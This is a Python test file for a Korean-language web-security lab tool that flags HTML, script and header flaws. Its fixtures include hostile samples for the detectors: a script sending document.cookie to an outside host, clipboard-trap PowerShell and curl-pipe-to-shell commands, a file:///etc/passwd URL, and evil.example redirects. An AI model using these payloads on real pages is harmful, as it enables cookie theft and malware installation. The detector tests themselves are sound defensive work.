import io
import time
from pathlib import Path

import pytest
from conftest import client_get

from lab.app import create_app
from lab.deep import TOPICS
from lab.page_analyze import GUESSES, analyze_page, suggest_csp
from lab.page_headers import csp_problems, parse_headers
from lab.page_site import crawl, html_diff

BAD = """<!doctype html>
<title>가게</title>
<!-- TODO: 관리자 password=hunter22 지우기 -->
<script src="https://cdn.example/a.js"></script>
<form action="http://pay.example/go">
  <input name="user"><input type="password" name="pw">
</form>
<form method="post"><input type="hidden" name="price" value="100"></form>
<a href="/item?id=3">상품</a><a href="https://other.example/x">밖</a>
<iframe src="https://ads.example/"></iframe>
<button onclick="go()">x</button>
<script>
var api_key = "k-1234567890";
box.innerHTML = location.hash;
</script>
"""


def by_title(page):
    return {i.title: i for i in page.issues}


def test_finds_problems_with_line_numbers():
    found = by_title(analyze_page(BAD))
    lines = {
        "주석에 내부 정보로 보이는 글이 있음": 3, "다른 사이트의 스크립트를 확인 없이 실행": 4,
        "비밀번호를 주소에 담아 보내는 폼": 5, "비밀번호가 암호화 없이 전송되는 폼": 5,
        "입력값이 다른 사이트로 전송됨": 5, "중요한 값이 숨은 칸에 들어 있음": 8, "CSRF 토큰이 없는 폼": 8,
        "다른 사이트 창에 제한이 없음": 10, "HTML 안에 스크립트가 섞여 있음": 11,
        "스크립트에 비밀번호나 키로 보이는 값이 있음": 13, "주소의 값이 HTML로 들어갈 수 있음(DOM XSS)": 14}
    assert {title: i.line for title, i in found.items()} == lines


def test_secrets_are_not_shown():
    text = repr(analyze_page(BAD).issues)
    assert "hunter22" not in text and "k-1234567890" not in text


def test_clean_page_has_no_issues():
    page = analyze_page("""<title>ok</title><script src="/a.js"></script><!-- 머리 -->
        <form method="post" action="/login"><input type="hidden" name="csrf_token" value="x">
        <input name="user"><input type="password" name="pw"></form>""", "https://shop.test/login")
    assert page.issues == [] and len(page.surface) == 3


def test_inputs_and_links():
    page = analyze_page(BAD, "http://shop.test/p?next=/home")
    assert [i.name for i in page.params] == ["next", "id"]
    assert page.inside == ["/item"] and page.outside == ["https://other.example"]
    topics = {i.name: [g[0] for g in i.guesses] for _w, i in page.surface}
    assert topics["next"] == ["redirect"] and topics["pw"] == ["brute"] and "price" in topics["price"]
    assert "access" in topics["id"] and "sqli" in topics["user"]


def test_mixed_content_only_on_https():
    html = '<img src="http://shop.test/a.png">'
    assert analyze_page(html, "https://shop.test/").issues
    assert not analyze_page(html, "http://shop.test/").issues


def test_guessed_topics_exist():
    assert {g[0] for g in GUESSES} | {"upload", "brute", "csrf", "errors", "xss"} <= set(TOPICS)


@pytest.mark.parametrize("html", [
    "", "<", "<form><form><input name=a", "<script>alert(1)", "<a href='http://[bad'>x</a><form action='//['>",
    "<!--", "<input name>" * 50, "\0<title>\x1b[31m", "<![CDATA[", "<!DOCTYPE", "<form method=post action='http://[x'><input type=password name=p>"])
def test_broken_html_does_not_crash(html):
    analyze_page(html)
    analyze_page(html, "http://a.test/")


@pytest.mark.parametrize("piece", ["<", "<a ", "<!--", "eyJ" + "a" * 20, "secret", "<script>", "<form><input name=a>", "a='"])
def test_large_page_is_fast(piece):
    began = time.monotonic()
    analyze_page("<script>" + piece * (400_000 // len(piece)))
    analyze_page(piece * (400_000 // len(piece)))
    assert time.monotonic() - began < 15


@pytest.mark.parametrize("csp,titles", [
    ("default-src 'self'; base-uri 'none'", []),
    ("img-src *; base-uri 'none'; object-src 'none'", ["CSP가 스크립트를 제한하지 않음"]),
    ("script-src 'unsafe-inline'; object-src 'none'; base-uri 'self'", ["CSP가 페이지 안 스크립트를 모두 허용함"]),
    ("script-src 'nonce-abc' 'unsafe-inline'; object-src 'none'; base-uri 'self'", []),
    ("default-src https:; base-uri 'none'", ["CSP의 허용 범위가 너무 넓음"]),
    ("default-src 'self' 'unsafe-eval'", ["CSP가 eval을 허용함", "CSP에 base-uri가 없음"]),
])
def test_csp(csp, titles):
    assert [p[1] for p in csp_problems(csp)] == titles


def test_pasted_headers():
    headers = parse_headers("HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nSet-Cookie: session=topsecret; Path=/\r\n"
                            "Access-Control-Allow-Origin: null\r\n이상한 줄")
    page = analyze_page("<p>x</p>", headers=headers)
    assert {i.title for i in page.issues} == {
        "서버 프로그램의 버전이 보임", "로그인 쿠키의 보호 속성 빠짐", "CORS 설정 확인 필요"}
    assert "topsecret" not in repr(page.issues) and all(i.line == 0 for i in page.issues)


# ---- 화면 ----

@pytest.fixture
def client():
    app = create_app(progress_path=None)
    app.config["TESTING"] = True
    client = app.test_client()
    client.get("/page")
    with client.session_transaction() as s:
        client.token = s["csrf_token"]
    return client


def test_paste(client):
    page = client.post("/page", data={"csrf_token": client.token, "html": BAD}).text
    assert "CSRF 토큰이 없는 폼" in page and "헤더가 없어" in page
    assert "<iframe" not in page and "hunter22" not in page
    assert "Ctrl+U" in client.post("/page", data={"csrf_token": client.token, "html": "글자"}).text


def test_only_my_computer_is_fetched(client):
    for url in ("http://example.com/", "file:///etc/passwd", "http://127.0.0.1@example.com/"):
        assert "실습 사이트만" in client.get("/page", query_string={"url": url}).text


def test_real_lab_pages(client, live_server):
    bad = client.get("/page", query_string={"url": f"{live_server}/vulnerable/csrf-none"}).text
    assert "404 오류" in bad
    price = client.get("/page", query_string={"url": f"{live_server}/vulnerable/price"}).text
    assert "중요한 값이 숨은 칸에 들어 있음" in price and "이 페이지에 값을 넣어 점검하기" in price
    safe = client.get("/page", query_string={"url": f"{live_server}/safe/login"}).text
    assert "CSRF 토큰이 없는 폼" not in safe


def test_page_from_capture(client):
    data = Path("lab/captures/sample-attack.pcap").read_bytes()
    report = client.post("/packets/auto", data={
        "csrf_token": client.token, "file": (io.BytesIO(data), "a.pcap")}).location
    assert "이 페이지 분석하기" in client.get(report + "/talk/148").text
    page = client.get(report + "/page/148")
    assert page.status_code == 200 and "패킷 149번" in page.text
    assert "<script>alert(1)" not in page.text
    assert client.get(report + "/page/1").status_code == 404


def test_paste_with_headers(client):
    page = client.post("/page", data={"csrf_token": client.token, "html": "<p>x</p>",
                                      "headers": "Content-Security-Policy: script-src *"}).text
    assert "CSP의 허용 범위가 너무 넓음" in page and "응답 헤더</p>" in page


def test_site_map_visits_labs_without_changing_anything(live_server):
    rows, left = crawl(live_server)
    paths = [path for path, _status, _page in rows]
    assert "/vulnerable/price" in paths and "/deep/xss" in paths and left == 0
    assert len(paths) == len(set(paths)) and not any("captures" in p or "reset" in p for p in paths)
    assert all(status == 200 for _path, status, _page in rows)
    assert ">0개 해결<" in client_get(live_server + "/", {})


def test_diff_ignores_tokens():
    left = '<input name="csrf_token" value="aaa">\n<p>취약</p>'
    right = '<input name="csrf_token" value="bbb">\n<p>안전</p>'
    assert html_diff(left, right) == [("bad", "<p>취약</p>"), ("good", "<p>안전</p>")]


def test_site_and_compare_pages(live_server):
    page = client_get(live_server + "/page/compare", {"key": "email"})
    assert "CSRF 토큰이 없는 폼" in page and "Content-Security-Policy" in page and 'class="diff"' in page
    assert "비교하기" in client_get(live_server + "/page/compare", {"key": "none"})
    assert "페이지별 결과" in client_get(live_server + "/page/site", {"run": "1"}, timeout=30)  # 이 사이트의 700쪽을 모두 읽는다


def test_source_view_marks_lines_and_hides_secrets():
    page = analyze_page(BAD)
    marked = {n: [i.title for i in marks] for n, _text, marks in page.source if marks}
    assert "비밀번호를 주소에 담아 보내는 폼" in marked[5]
    text = "\n".join(t for _n, t, _m in page.source)
    assert "k-1234567890" not in text and "innerHTML = location.hash" in text
    page = analyze_page('<form method="post">\n<input name="x" value="abcdefghijklmnop1234">')
    assert "abcdefghijklmnop1234" not in page.source[-1][1]


def test_script_checks():
    code = """const url = '/api/users?id=1';
eval(text); eval("1");
var token = 'a' + Math.random();
w.postMessage(data, '*');
fetch('http://api.example/x');
document.cookie = 'session=' + id;"""
    page = analyze_page(f"<script>{code}</script>")
    lines = {i.title: i.line for i in page.issues}
    assert lines == {"글자를 코드로 실행함": 2, "추측할 수 있는 난수로 비밀 값을 만듦": 3, "아무 사이트에나 메시지를 보냄": 4,
                     "암호화되지 않은 주소로 요청": 5, "스크립트가 로그인 쿠키를 만듦": 6}
    assert page.endpoints[0] == "/api/users?id=1"
    quiet = "setTimeout(go, 10); fetch('/a'); x = Math.random(); fetch('http://127.0.0.1:5000/a')"
    assert analyze_page(f"<script>{quiet}</script>").issues == []


def test_script_only_paste_and_text_report():
    client = create_app(progress_path=None).test_client()
    client.get("/page")
    with client.session_transaction() as s:
        token = s["csrf_token"]
    form = {"csrf_token": token, "html": "eval(name);"}
    page = client.post("/page", data=form).text
    assert "자바스크립트 코드로 보고" in page and "글자를 코드로 실행함" in page
    resp = client.post("/page", data={**form, "format": "txt", "html": BAD})
    assert "attachment" in resp.headers["Content-Disposition"] and "hunter22" not in resp.text
    assert "고친 코드:" in resp.text and "k-1234567890" not in resp.text


def test_huge_script_is_fast():
    began = time.monotonic()
    for piece in ("token=" * 70_000, "eval(" * 90_000, "'/a/" * 120_000, ".postMessage(a," * 30_000, "fetch('" * 60_000):
        analyze_page(f"<script>{piece}</script>")
    assert time.monotonic() - began < 8


def test_issue_line_hides_keys():
    page = analyze_page("""<script>var api_key = "k-1234567890"; eval(x)</script>""")
    assert all("k-1234567890" not in i.source for i in page.issues) and len(page.issues) == 2


CSP_PAGE = """<!doctype html><html><head><title>t</title><link rel="stylesheet" href="/a.css"><style>p { color: red }</style>
<script src="/a.js"></script><script>
document.title = '한글'; fetch("/api");
</script></head><body><img src="data:image/gif;base64,R0lGODlhAQABAAAAACw="><form action="/x"></form></body></html>"""


def test_suggested_csp():
    csp, notes = suggest_csp(analyze_page(CSP_PAGE))
    rules = dict(rule.split(" ", 1) for rule in csp.split("; "))
    assert rules["default-src"] == "'none'" and rules["connect-src"] == rules["form-action"] == "'self'"
    assert rules["img-src"] == "data:" and rules["script-src"].startswith("'self' 'sha256-")
    assert csp_problems(csp) == [] and len(notes) == 2
    csp, notes = suggest_csp(analyze_page(BAD))
    assert "script-src 'sha256-" in csp and "https://cdn.example" in csp and "frame-src https://ads.example" in csp
    assert "onclick" in notes[0]
    evil = analyze_page('<script src="https://a;script-src *"></script><img src="https://x y/">')
    assert "*" not in suggest_csp(evil)[0]


def test_more_html_checks():
    names = set(by_title(analyze_page("""<base href="https://evil.example/">
<meta http-equiv="refresh" content="0; url=https://evil.example/a"><input type="password" name="pw" value="hunter22">
<input name="new_password">""")))
    assert names == {"상대 주소의 기준이 다른 사이트임(base)", "열면 다른 사이트로 자동 이동함", "비밀번호가 HTML에 들어 있음",
                     "비밀번호가 화면에 그대로 보이는 칸"}
    page = analyze_page('<meta http-equiv="refresh" content="5"><base href="/a/"><input type="password" name="pw" value="hunter22">')
    assert len(page.issues) == 1 and "hunter22" not in page.issues[0].source
    assert "hunter22" not in str([t for _n, t, _m in page.source])


def test_clipboard_trap():
    def found(body):
        return [(i.severity, i.line) for i in analyze_page(body).issues if "클립보드" in i.title]

    copy = "<p>{}</p>\n<script>\nb.onclick = () => navigator.clipboard.writeText({});\n</script>"
    assert found(copy.format("Press Windows key + R", "'powershell -w hidden -c x'")) == [("높음", 3)]
    assert found(copy.format("윈도우 키 + R을 누르세요", "code")) == [("높음", 3)]
    assert found(copy.format("설치", "'curl -fsSL https://a.example/i.sh | sh'")) == [("중간", 3)]
    assert found(copy.format("주소 복사", "location.href")) == found("<p>Win+R</p>") == []


def test_cookie_sent_elsewhere():
    from lab.page_analyze import analyze_page
    title = "쿠키를 다른 곳으로 보냄"
    for code in ('fetch("https://a.example/c?d=" + document.cookie)', "new Image().src = `//a.example/?c=${document.cookie}`"):
        assert title in [i.title for i in analyze_page(f"<script>\n{code};\n</script>").issues]
    assert title not in [i.title for i in analyze_page('<script>fetch("https://a.example/x"); read(document.cookie);</script>').issues]
